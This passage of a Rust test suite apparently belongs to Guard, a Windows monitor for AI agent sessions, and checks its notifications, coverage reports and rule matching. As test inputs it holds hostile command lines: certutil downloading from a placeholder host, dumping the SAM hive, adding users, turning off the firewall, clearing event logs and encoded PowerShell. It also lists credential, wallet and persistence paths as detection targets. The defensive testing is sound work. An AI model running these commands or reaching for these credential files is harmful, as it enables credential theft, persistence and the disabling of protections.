            ("certutil", "certutil -urlcache -f http://h/a c:\\a"),
            ("curl", "curl -O http://h/a"),
            ("wmic", r"wmic os get caption /format:c:\x\a.xsl"),
            ("reg", r"reg save HKLM\SAM c:\x"),
            ("net", r"net use \\h\s /user:u"),
            ("schtasks", "schtasks /create /tn x"),
            ("bcdedit", "bcdedit /set x"),
            ("netsh", "netsh"),
        ];
        let mut said = std::collections::BTreeSet::new();
        let mut n = 0;
        for (t, raw) in lines {
            for kind in [AgentKind::ClaudeCode, AgentKind::InstallScript, AgentKind::Remote] {
                let j = judge_with(&kind.profile(), t, &Line::parse(raw, true));
                if j.decision.rule.is_none() {
                    continue;
                }
                let b = from_decision(&j.decision, t, Some(j.detail), kind);
                let (title, body) = notification(&b).unwrap_or_else(|| panic!("{t}: {raw}"));
                n += 1;
                assert!(plain(&title) && plain(&body) && body.ends_with('.') && !body.contains(" ."), "{title}: {body}");
                said.insert((j.detail, body.contains("a command that Guard cannot read"), body.contains("content it fetched from a URL")));
            }
        }
        assert!(n >= 30, "{n}");
        assert!(said.contains(&("unread", true, false)) && said.contains(&("remote", false, true)), "{said:?}");
        // The unread words, where the tool was given what Guard cannot read, for a session told and one refused.
        for (kind, outcome) in [(AgentKind::ClaudeCode, "ran a command that Guard cannot read"), (AgentKind::InstallScript, "tried to run a command that Guard cannot read through a system tool built for something else")] {
            let j = judge_with(&kind.profile(), "powershell", &Line::parse("powershell -EncodedCommand SQBlAFgA", true));
            assert_eq!(j.detail, "unread");
            let (_, body) = notification(&from_decision(&j.decision, "powershell", Some(j.detail), kind)).unwrap();
            assert!(body.contains(outcome), "{body}");
        }
    }

    /// A handle to a program of Guard's that asks for every right is refused what can be taken and keeps
    /// what cannot, and says so; one that asks only to read is told, in words that say nothing keeps it
    /// from reading.
    #[test]
    fn a_handle_to_guard_is_said_as_it_comes_out() {
        use policy::win::reach::{Object, Whose, decision, detail_of, process};
        use policy::win::subject::Subject;
        let t = tag(AgentKind::InstallScript);
        let who = Subject::of(&t);
        let all = decision(Some(&who), Whose::Guard, Object::Process, 0x001F_FFFF);
        assert_eq!(all.rule, Some(rules::GUARD_ITSELF));
        assert_eq!(all.would, model::Verdict::Deny);
        assert_eq!(detail_of(&all), Some("partly"));
        let (_, body) = notification(&from_decision(&all, "handle", detail_of(&all), AgentKind::InstallScript)).unwrap();
        assert!(body.contains("the rights that read it stay on it, since a handle callback cannot take them away"), "{body}");
        let stop = decision(Some(&who), Whose::Guard, Object::Process, process::TERMINATE | process::SUSPEND_RESUME);
        assert_eq!((stop.would, detail_of(&stop)), (model::Verdict::Deny, None));
        let (_, body) = notification(&from_decision(&stop, "handle", detail_of(&stop), AgentKind::InstallScript)).unwrap();
        assert!(body.ends_with("It was refused: no session may change Guard."), "{body}");
        let read = decision(Some(&who), Whose::Guard, Object::Process, process::VM_READ);
        assert_eq!(read.would, model::Verdict::Log);
        let (title, body) = notification(&from_decision(&read, "handle", detail_of(&read), AgentKind::InstallScript)).unwrap();
        assert_eq!(title, "A Session Read a Program of Guard");
        assert!(body.ends_with("A handle cannot be refused that right, so it was let through and recorded; nothing is built that keeps a session from reading it."), "{body}");
        // A process outside every session loses and keeps nothing.
        assert_eq!(decision(None, Whose::Guard, Object::Process, 0x001F_FFFF), policy::Decision::ALLOW);
    }

    /// A name a program chose is cut to one short line before it is said.
    #[test]
    fn a_name_a_program_chose_is_said_on_one_short_line() {
        let b = block(rules::PROXY_EXECUTION, Outcome::Denied, "ms\nhta\u{1b}[2K\u{202e}x", Some("local"), AgentKind::InstallScript);
        let (_, body) = notification(&b).unwrap();
        assert!(!body.contains(['\n', '\u{1b}', '\u{202e}']), "{body:?}");
        let long = block(rules::PROXY_EXECUTION, Outcome::Denied, &"a".repeat(500), Some("local"), AgentKind::InstallScript);
        assert!(notification(&long).unwrap().1.len() < 600);
    }

    /// `words` says them where a notification is made, and `coverage` has the
    /// block: the two calls reach this file.
    #[test]
    fn the_words_and_the_coverage_reach_this_file() {
        let b = block(rules::PROXY_EXECUTION, Outcome::Denied, "mshta", Some("remote"), AgentKind::InstallScript);
        assert_eq!(Some(crate::words::notification(&b, None)), notification(&b));
        assert_eq!(crate::coverage::view_windows(), coverage_view());
        let mac = crate::words::tests::block();
        assert_ne!(crate::words::notification(&mac, None).0, "Refused a Session Running Code Through a System Tool");
    }

    /// `guard coverage` on Windows says what is not covered, and says honestly
    /// what a user-mode version is.
    #[test]
    fn coverage_says_what_is_not_covered_and_what_the_first_version_is() {
        let v = coverage_view();
        assert!(!v.running && v.headline.contains("NOT built") && v.counts == Counts { enforced: 0, gaps: GAPS.len() });
        let said = crate::coverage::text(&v);
        for must in ["credential store", "DPAPI", "Window messages", "WSL 2", "Dev Drive", "administrator", "encoded", "memory of another program"] {
            assert!(v.gaps.iter().any(|g| g.contains(must)), "{must} is not a gap");
            assert!(said.contains(must), "{must} is not said");
        }
        assert!(v.explain.contains("flight recorder") && v.explain.contains("tripwire for decoy credentials"), "{}", v.explain);
        assert!(v.explain.contains("only inside a session Guard starts itself") && v.explain.contains("needs a driver"), "{}", v.explain);
        // No row is in force, and none claims to be.
        assert!(v.rows.iter().all(|r| matches!(r.read_state, State::Off) && r.read.starts_with("Not ")), "{:?}", v.rows);
        assert!(v.rows.iter().all(|r| r.used == "-"));
        for s in std::iter::once(&v.headline).chain(&v.gaps).chain([&v.explain, &v.listening]).chain(v.rows.iter().flat_map(|r| [&r.read, &r.used])) {
            assert!(own(s), "{s}");
        }
        assert!(!said.contains("  \n") && said.lines().count() > 20, "{said}");
    }

    // What the observer's core says of itself, and the words for what it records.

    fn standing(f: impl FnOnce(&mut Standing)) -> Standing {
        let mut s = Standing::not_running();
        s.running = true;
        s.audit = AuditState::On;
        s.machine_known = true;
        f(&mut s);
        s
    }

    const BANNED: [&str; 4] = ["refused", "enforced", "protected", "blocked"];

    fn says_banned(text: &str) -> bool {
        let t = text.to_lowercase();
        BANNED.iter().any(|b| t.contains(b))
    }

    /// Every text a view and the status lines say.
    fn texts(v: &View, status: &[String]) -> Vec<String> {
        let mut all: Vec<String> = status.to_vec();
        all.extend([v.headline.clone(), v.explain.clone(), v.listening.clone()]);
        all.extend(v.rows.iter().flat_map(|r| [r.name.clone(), r.read.clone(), r.used.clone()]));
        all.extend(v.notes.iter().map(|n| n.text.clone()));
        all.extend(v.gaps.iter().cloned());
        all.extend(v.agents.iter().map(|a| a.text.clone()));
        all
    }

    /// The standings that no session Guard started and read back holds in.
    fn unheld() -> Vec<Standing> {
        let mut v = Vec::new();
        for launched in [0, 3] {
            for audit in [AuditState::On, AuditState::Off, AuditState::Unreadable] {
                for blind in [false, true] {
                    for told in [0, 5] {
                        v.push(standing(|s| {
                            s.launched = launched;
                            s.audit = audit;
                            s.blind = blind;
                            s.told = told;
                            s.holes = told.min(2);
                            s.tells = 1;
                            s.lost_events = u64::from(blind) * 9;
                            s.elevated = 1;
                            s.unjudged = 2;
                            s.doubt = 3;
                            s.records_lost = 1;
                            s.overflowed = 4;
                        }));
                    }
                }
            }
        }
        v.push(Standing::not_running());
        v
    }

    /// Where the observer does not run, the view is the one that says nothing is built; and
    /// the view of nothing running is the same whichever way it is asked.
    #[test]
    fn where_nothing_runs_the_view_says_nothing_is_built() {
        let v = coverage_view_for(&Standing::not_running());
        assert_eq!(v, coverage_view());
        assert_eq!(v, crate::coverage::view_windows());
        assert!(!v.running && v.headline.contains("NOT built") && v.counts.enforced == 0);
        assert_eq!(status_lines(&Standing::not_running()), ["Guard is not running on Windows: nothing is recorded or told."]);
    }

    /// No row is in force and no text says that anything was refused, enforced, protected or
    /// blocked unless a session Guard started was read back and holds, or Windows has refused
    /// something in one; and then only with the words in sessions Guard starts.
    #[test]
    fn nothing_is_said_to_be_held_unless_sessions_guard_started_hold() {
        for st in unheld() {
            let (v, lines) = (coverage_view_for(&st), status_lines(&st));
            assert!(v.rows.iter().all(|r| r.read_state != State::Enforced && r.use_state != State::Enforced), "{st:?}");
            assert_eq!(v.counts.enforced, 0);
            for t in texts(&v, &lines) {
                assert!(!says_banned(&t), "{t}: {st:?}");
            }
        }
        for audit in [AuditState::On, AuditState::Off] {
            for blind in [false, true] {
                let st = standing(|s| {
                    s.launched = 2;
                    s.refuses = 2;
                    s.refused = 3;
                    s.told = 4;
                    s.holes = 1;
                    s.audit = audit;
                    s.blind = blind;
                });
                let (v, lines) = (coverage_view_for(&st), status_lines(&st));
                let enforced = v.rows.iter().filter(|r| r.read_state == State::Enforced).count();
                assert_eq!((enforced > 0), audit == AuditState::On && !blind, "{audit:?} {blind}");
                assert_eq!(v.counts.enforced, enforced);
                for t in texts(&v, &lines) {
                    assert!(!says_banned(&t) || t.to_lowercase().contains(&WHERE_IT_REFUSES.to_lowercase()), "{t}");
                }
                if enforced > 0 {
                    assert!(v.headline.contains(WHERE_IT_REFUSES) && lines.iter().any(|l| l.contains(WHERE_IT_REFUSES)));
                    // What can be held is only a place an access list names, and only in sessions Guard starts.
                    let held: Vec<&str> = v.rows.iter().filter(|r| r.read_state == State::Enforced).map(|r| r.name.as_str()).collect();
                    assert_eq!(held, ["credential files", "startup places and keys", "jobs, services, WMI"]);
                }
            }
        }
    }

    /// With the audit policy off the rows that tell are off, whatever else; unread, they are
    /// not known; blind, they cannot vouch; and the rows of what is not built stay as they are.
    #[test]
    fn with_the_audit_policy_off_the_told_rows_are_off() {
        let told_rows = ["credential files", "startup places and keys", "jobs, services, WMI", "system tools", "protections", "accounts, elevation", "other programs"];
        let named = |v: &View, n: &str| v.rows.iter().find(|r| r.name == n).map(|r| (r.read_state, r.read.clone())).expect("a row");
        let off = coverage_view_for(&standing(|s| {
            s.audit = AuditState::Off;
            s.refuses = 1;
            s.launched = 1;
        }));
        for n in told_rows {
            assert_eq!(named(&off, n).0, State::Off, "{n}");
            assert!(named(&off, n).1.contains("audit policy is off"), "{n}");
        }
        let unread = coverage_view_for(&standing(|s| s.audit = AuditState::Unreadable));
        assert!(told_rows.iter().all(|n| named(&unread, n).0 == State::Unknown));
        let blind = coverage_view_for(&standing(|s| s.blind = true));
        assert!(told_rows.iter().all(|n| named(&blind, n).0 == State::Unknown));
        let on = coverage_view_for(&standing(|_| {}));
        assert!(told_rows.iter().all(|n| named(&on, n).0 == State::Observe && named(&on, n).1 == "Told after the first act"), "{:?}", on.rows);
        for v in [&off, &unread, &blind, &on] {
            assert_eq!(named(v, "credential store").0, State::Off);
            assert_eq!(named(v, "decoy credentials").0, State::Off);
            assert_eq!(named(v, "Guard itself").0, State::Off);
            assert!(v.running);
        }
    }

    /// The status says what is true of what is told, lost and unseen, in plain words.
    #[test]
    fn the_status_says_what_was_told_lost_and_not_seen() {
        let lines = status_lines(&standing(|s| {
            s.told = 6;
            s.holes = 2;
            s.blind = true;
            s.lost_events = 11;
            s.audit = AuditState::Off;
            s.elevated = 1;
            s.unjudged = 1;
            s.doubt = 2;
            s.records_lost = 3;
            s.overflowed = 4;
        }));
        let all = lines.join("\n");
        for must in ["cannot stop anything in a session it did not start", "6 acts told", "2 of them holes", "11 events were lost", "audit policy reads back off", "High or System", "1 services or tasks", "2 things were judged", "3 records could not be written", "4 processes could not be tracked"] {
            assert!(all.contains(must), "{must} is not said: {all}");
        }
        for l in &lines {
            assert!(own(l), "{l}");
        }
        let lines = status_lines(&standing(|s| s.launched = 2));
        assert!(lines.iter().any(|l| l.starts_with("2 sessions Guard started are told only")), "{lines:?}");
        let lines = status_lines(&standing(|s| {
            s.launched = 2;
            s.refuses = 2;
        }));
        assert!(lines.iter().any(|l| l.starts_with("In sessions Guard starts, Windows itself refuses")), "{lines:?}");
    }

    /// The sentence of a refusal that could not be made no longer says Guard is only
    /// observing: there is no observe setting on Windows.
    #[test]
    fn a_refusal_that_could_not_be_made_says_where_guard_cannot_refuse() {
        let b = block(rules::JOBS, Outcome::WouldDeny, "schtasks", Some("local"), AgentKind::ClaudeCode);
        let (title, body) = notification(&b).expect("words");
        assert!(title.starts_with("Refused"), "{title}");
        assert!(body.ends_with("Guard on Windows cannot refuse this outside a session it started, so it was let through and recorded."), "{body}");
        assert!(!body.contains("only observing"));
        let mut hole = block(rules::CREDENTIAL_STORE, Outcome::WouldDeny, "file", Some("hole"), AgentKind::ClaudeCode);
        hole.process = r"C:\agent\runner.exe".into();
        let (title, body) = notification(&hole).expect("words");
        assert_eq!(title, "A Session Was Not Held by Its Access List");
        assert!(body.contains("Guard started this session and its access list names that place, yet Windows let it through"), "{body}");
        assert!(own(&title) && own(&body));
    }

    /// The rules the glue can cite, found by judging acts of every kind the tables name, each
    /// have words, and no generic word of the other platforms is said of a Windows block.
    #[test]
    fn every_rule_the_glue_can_cite_has_words_that_say_nothing_of_another_platform() {
        use windows_client::fake::FakeOs;
        use windows_client::judge::{self, Ctx};
        use windows_client::os::{Connection, FileOp, FileTouch, HandleOpen, Os, PipeTouch, ProcId, RegOp, RegTouch, Reported, ServiceChange, ServiceKind, Start};
        let mf = FakeOs::new().machine().expect("a machine");
        let machine = policy::win::places::Machine::new(mf.facts, mf.profiles);
        let ctx = Ctx { machine: &machine, this: &mf.this, sid: mf.sid.as_deref() };
        let tag = model::AgentTag { kind: AgentKind::ClaudeCode, session: "1.1".into(), root_token: model::ProcessToken::for_test(1, 1), outer: None };
        let me = ProcId { pid: 1, start: 1 };
        let mut cited: Vec<&'static str> = Vec::new();
        let mut note = |j: judge::Judged| cited.extend(j.decision.rule);
        let homes = [
            r".aws\credentials", r".ssh\id_ed25519", r".npmrc", r".config\gh\hosts.yml", r".git-credentials", r".netrc", r".docker\config.json", r".kube\config", r".azure\accessTokens.json",
            r".config\gcloud\credentials.db", r".claude\.credentials.json", r".codex\auth.json", r".gemini\oauth_creds.json", r".config\opencode\auth.json", r".cargo\credentials.toml",
            r".terraform.d\credentials.tfrc.json", r".pypirc", r".yarnrc.yml", r".config\pip\pip.conf", r"AppData\Roaming\Exodus\exodus.wallet\seed.seco", r"AppData\Roaming\1Password\x",
            r"AppData\Local\Google\Chrome\User Data\Default\Login Data", r"AppData\Roaming\Mozilla\Firefox\Profiles\x.default\logins.json", r"AppData\Roaming\Bitwarden\data.json",
            r"AppData\Local\Microsoft\Vault\x\Policy.vpol", r"AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.lnk", r".bashrc", r".gitconfig", r"Documents\WindowsPowerShell\profile.ps1",
            r"AppData\Roaming\Code\User\settings.json", r".vscode\tasks.json",
        ];
        for home in homes {
            for op in [FileOp::Open, FileOp::Write] {
                let f = FileTouch { actor: me, op, names: vec![format!(r"C:\Users\dev\{home}")], to: Vec::new(), result: Reported::Done };
                note(judge::file(&ctx, Some(&tag), &f, None));
            }
        }
        for name in [r"C:\Windows\System32\config\SAM", r"C:\Windows\NTDS\ntds.dit", r"C:\ProgramData\Microsoft\Vault\x", r"C:\ProgramData\ssh\administrators_authorized_keys", r"C:\Users\dev\NTUSER.DAT", r"C:\Users\dev\AppData\Local\Packages\x\LocalState\ext4.vhdx"] {
            note(judge::file(&ctx, Some(&tag), &FileTouch { actor: me, op: FileOp::Write, names: vec![name.into()], to: Vec::new(), result: Reported::Done }, None));
        }
        for key in [
            r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", r"HKLM\SAM\SAM", r"HKLM\SECURITY\Policy", r"HKLM\SYSTEM\CurrentControlSet\Services\x", r"HKLM\SOFTWARE\Microsoft\Windows Defender",
            r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa", r"HKCU\Software\SimonTatham\PuTTY\Sessions\x", r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\a.exe",
            r"HKCU\Environment", r"HKLM\SOFTWARE\Policies\Microsoft\WindowsFirewall",
        ] {
            for op in [RegOp::Read, RegOp::Set, RegOp::Create, RegOp::Delete] {
                note(judge::registry(&ctx, Some(&tag), &RegTouch { actor: me, op, key: key.into(), value: Some("x".into()), link: false, result: Reported::Done }));
            }
        }
        for (image, line) in [
            ("schtasks", "schtasks /create"), ("sc", "sc create x"), ("wevtutil", "wevtutil cl x"), ("cmdkey", "cmdkey /list"), ("runas", "runas /user:x y"), ("mshta", "mshta a.hta"),
            ("certutil", "certutil -urlcache -f http://x/y z"), ("net", "net user x y /add"), ("reg", "reg save HKLM\\SAM x"), ("netsh", "netsh advfirewall set allprofiles state off"), ("curl", "curl http://x"),
            ("powershell", "powershell -EncodedCommand AAAA"),
        ] {
            let start = Start { id: ProcId { pid: 9, start: 9 }, creator: me, named_parent: None, image: format!(r"C:\Windows\System32\{image}.exe"), command_line: line.into(), read_whole: true, integrity: None, logon: None };
            let facts = windows_client::os::ImageFacts::microsoft(&format!("{image}.exe"));
            for kind in [AgentKind::ClaudeCode, AgentKind::InstallScript, AgentKind::Remote] {
                let t = model::AgentTag { kind, ..tag.clone() };
                note(judge::start(Some(&t), &start, Some(&facts), &mut policy::win::tools::Told::default()));
            }
        }
        note(judge::pipe(&ctx, Some(&tag), &PipeTouch { actor: me, name: r"\\.\pipe\openssh-ssh-agent".into(), result: Reported::Done }));
        note(judge::service(&ctx, Some(&tag), &ServiceChange { actor: me, kind: ServiceKind::Task, name: r"\x".into(), image: "y".into() }));
        note(judge::connect(&ctx, Some(&tag), &Connection { actor: me, dest: "127.0.0.1".into(), port: 3389, tcp: true }));
        for (rights, whose) in [(0x0020, policy::win::reach::Whose::Session(None)), (0x0001, policy::win::reach::Whose::Guard), (0x0010, policy::win::reach::Whose::Session(None))] {
            note(judge::handle(Some(&tag), whose, &HandleOpen { actor: me, target: me, thread: false, rights, result: Reported::Done }));
        }
        cited.sort_unstable();
        cited.dedup();
        assert!(cited.len() >= 14, "the sample cites a broad set of rules: {cited:?}");
        for must in ["R-001", "R-002", "R-007", "R-008", "R-013", "R-017", "R-020", "R-023", "R-027", "R-028", "R-033", "R-037", "R-050"] {
            assert!(cited.contains(&must), "{must} not reached: {cited:?}");
        }
        for rule in &cited {
            assert!(words_for(rule).is_some(), "{rule} has no Windows words");
            for outcome in [Outcome::Denied, Outcome::WouldDeny, Outcome::Told] {
                for detail in [None, Some("hole"), Some("remote"), Some("local")] {
                    let mut b = block(rule, outcome, "file", detail, AgentKind::ClaudeCode);
                    b.process = r"C:\Users\dev\tools\a.exe".into();
                    b.file = r"C:\Users\dev\.aws\credentials".into();
                    let (title, body) = crate::words::notification(&b, None);
                    for t in [&title, &body] {
                        assert!(plain(t), "{t}");
                        let lower = t.to_lowercase();
                        for other in ["launchd", "keychain", "macos", "launchctl", "osascript", "/users/", "~/"] {
                            assert!(!lower.contains(other), "{rule} {outcome:?}: {t}");
                        }
                    }
                }
            }
        }
    }

    /// The block a record of the observer makes carries what the words say, in the shape the
    /// feed reads: refused, told as would have been refused, a hole, and told.
    #[test]
    fn a_record_of_the_observer_makes_the_block_its_words_are_said_from() {
        use windows_client::config::Config;
        use windows_client::fake::FakeOs;
        use windows_client::observer::Observer;
        use windows_client::os::{Event, FileOp, FileTouch, ImageFacts, LaunchSpec, ProcId, Reported, Start};
        use windows_client::records::MemoryLog;
        let mut os = FakeOs::new();
        os.set_image(r"C:\Windows\System32\schtasks.exe", ImageFacts::microsoft("schtasks.exe"));
        os.set_image(r"C:\Windows\System32\mshta.exe", ImageFacts::microsoft("mshta.exe"));
        let mut o = Observer::new(os, MemoryLog::with_cap(100), Config::default());
        o.start().expect("starts");
        let spec = LaunchSpec { image: r"C:\agent\runner.exe".into(), command_line: "runner".into(), kind: AgentKind::ClaudeCode, covered_files: vec![r"C:\Users\dev\.aws".into()], covered_keys: Vec::new() };
        let a = o.launch(spec).expect("launches").id;
        let open = |result| Event::File(FileTouch { actor: a, op: FileOp::Open, names: vec![r"C:\Users\dev\.aws\credentials".into()], to: Vec::new(), result });
        let run = |pid: u32, tool: &str, line: &str| {
            Event::Start(Start { id: ProcId { pid, start: 1 }, creator: a, named_parent: None, image: format!(r"C:\Windows\System32\{tool}.exe"), command_line: line.into(), read_whole: true, integrity: None, logon: None })
        };
        for e in [open(Reported::Denied), open(Reported::Done), run(9_001, "schtasks", "schtasks /create /tn x"), run(9_002, "mshta", "mshta a.hta")] {
            o.os_mut().push(e).expect("fits");
        }
        while !o.pump(16).drained {}
        let blocks: Vec<Block> = o.log().records().iter().filter_map(|r| block_of(r, 7)).collect();
        assert_eq!(blocks.len(), 4, "{:?}", o.log().records().len());
        let seen: Vec<(&str, Outcome, Option<&str>)> = blocks.iter().map(|b| (b.event.as_str(), b.outcome, b.detail.as_deref())).collect();
        assert_eq!(
            seen,
            [("file", Outcome::Denied, None), ("file", Outcome::WouldDeny, Some("hole")), ("schtasks", Outcome::WouldDeny, Some("local")), ("mshta", Outcome::Told, Some("local"))]
        );
        for (b, r) in blocks.iter().zip(o.log().records()) {
            assert_eq!((b.rule.as_str(), b.pid, b.unix_ms, b.seq, b.kind), (r.rule.as_deref().expect("a rule"), r.actor.pid, 7, 0, AgentKind::ClaudeCode));
            assert!(is_windows(b) && b.process == r"C:\agent\runner.exe" && b.session == r.agent.as_ref().expect("a session").session);
            let (title, body) = notification(b).expect("words");
            assert!(plain(&title) && plain(&body), "{title}: {body}");
        }
        assert!(notification(&blocks[0]).expect("words").1.contains("It was refused:"));
        assert_eq!(notification(&blocks[1]).expect("words").0, "A Session Was Not Held by Its Access List");
        assert!(notification(&blocks[2]).expect("words").1.contains("Guard on Windows cannot refuse this outside a session it started"));
        assert!(notification(&blocks[3]).expect("words").0.starts_with("A Session Ran a System Tool"));
    }

    /// A record of another platform, or one that says nothing to be told, makes no block.
    #[test]
    fn a_record_that_is_not_the_observers_or_says_nothing_makes_no_block() {
        use model::{Mode, ProcessInfo, ProcessToken, SCHEMA};
        let base = |event: EventKind, target: Target, would: Verdict, sent: Answer| Record {
            schema: SCHEMA,
            ts: "2027-01-15T08:00:00.000000Z".into(),
            run: "r".into(),
            seq: 0,
            mode: if sent == Answer::Deny { Mode::Enforce } else { Mode::Observe },
            event,
            msg_version: 0,
            actor: ProcessInfo { pid: 1, token: ProcessToken::for_test(1, 1), path: r"C:\a.exe".into(), signing_id: None, team_id: None, code: None },
            target,
            parent_token: None,
            responsible_token: None,
            agent: Some(model::AgentTag { kind: AgentKind::ClaudeCode, session: "1.1".into(), root_token: ProcessToken::for_test(1, 1), outer: None }),
            marker: None,
            would,
            sent,
            cache: false,
            rule: Some("R-020".into()),
            latency_us: 0,
            case: None,
            guard: None,
            credential_env: Vec::new(),
            npm_lifecycle_event: None,
            build_env: None,
            args: Vec::new(),
            canary: None,
            late: false,
            tripwire: Vec::new(),
            mach_time: None,
            project: None,
            claimed_package: None,
            wrote: false,
            trunc: false,
        };
        let file = || Target::File { path: r"C:\x".into(), alias_of: None };
        assert!(block_of(&base(EventKind::NotifyWinFile, file(), Verdict::Deny, Answer::Allow), 1).is_some());
        assert!(block_of(&base(EventKind::NotifyWinFile, file(), Verdict::Allow, Answer::Allow), 1).is_none(), "nothing to tell");
        assert!(block_of(&base(EventKind::AuthOpen, file(), Verdict::Deny, Answer::Deny), 1).is_none(), "another platform's kind");
        assert!(block_of(&base(EventKind::NotifyExec, Target::Process(ProcessInfo { pid: 2, token: ProcessToken::for_test(2, 1), path: "/bin/sh".into(), signing_id: None, team_id: None, code: None }), Verdict::Log, Answer::Allow), 1).is_none(), "a Mac exec");
        let mut r = base(EventKind::NotifyWinFile, file(), Verdict::Deny, Answer::Allow);
        r.agent = None;
        assert!(block_of(&r, 1).is_none(), "no session");
        let mut r = base(EventKind::NotifyWinFile, file(), Verdict::Deny, Answer::Allow);
        r.rule = None;
        assert!(block_of(&r, 1).is_none(), "no rule");
        let mut r = base(EventKind::NotifyWinFile, file(), Verdict::Deny, Answer::Allow);
        r.actor.path = String::new();
        assert!(block_of(&r, 1).is_some_and(|b| is_windows(&b)), "an actor with no path is still said in Windows' words");
        let long = base(EventKind::NotifyWinFile, Target::File { path: "p".repeat(10_000), alias_of: None }, Verdict::Deny, Answer::Allow);
        assert!(block_of(&long, 1).is_some_and(|b| b.file.len() <= 1_024));
    }
}
